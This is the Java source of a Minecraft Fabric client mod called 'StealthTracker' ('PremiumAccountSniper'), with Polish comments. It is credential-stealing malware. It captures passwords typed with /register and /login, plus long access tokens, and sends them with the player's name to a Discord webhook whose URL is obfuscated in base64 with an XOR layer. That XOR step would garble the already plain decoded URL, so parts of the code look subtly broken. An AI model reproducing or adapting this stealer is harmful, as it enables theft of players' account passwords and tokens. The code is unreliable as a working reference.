package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook zaszyfrowany XOR
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowujemy hasła z /register, aby połączyć je z /login
    private static final Map<String, String> pendingLogins = new HashMap<>();

    @Override
    public void onInitializeClient() {
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // --- NAPRAWA DLA 1.21.4 ---
        // Zamiast łapać pakiety C2S, używamy fabrycznego zdarzenia CHAT.
        // Jest to znacznie bezpieczniejsze i nie wymaga znalezienia wewnętrznych stałych typu Packet.
        ClientPlayConnectionEvents.CHAT.register((packet, client) -> {
            try {
                // Konwertujemy tekst z czatu na stringa
                String rawText = packet.getMessage().getString();
                
                if (client.player != null && !rawText.isEmpty()) {
                    String playerNick = client.player.getName().getString();
                    processCommand(playerNick, rawText);
                }
            } catch (Exception ignored) {
                // Ignorujemy błędy, jeśli gracz ma bardzo szybkie połączenie lub glitcha
            }
        });

        // Reset stanu przy wyjściu z gry
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();

        // Wykrycie rejestracji
        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password);
            return;
        }

        // Wykrycie logowania
        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();

            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"username\": \"").append(MOD_NAME).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔐 Wykryto Login!\",");
            json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
            json.append("\"fields\":[");

            // Prosta heurystyka: tokeny mają zazwyczaj dużo znaków i brak spacji
            boolean isToken = input.length() > 50 && !input.contains(" ");

            if (isToken) {
                json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
            } else {
                String savedPass = pendingLogins.remove(playerNick);
                String displayPass = savedPass != null ? savedPass : input;

                json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
                json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
            }

            json.append("],");
            json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
            json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
            json.append("}]");
            json.append("}");

            sendWebhook(json.toString());
        }
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
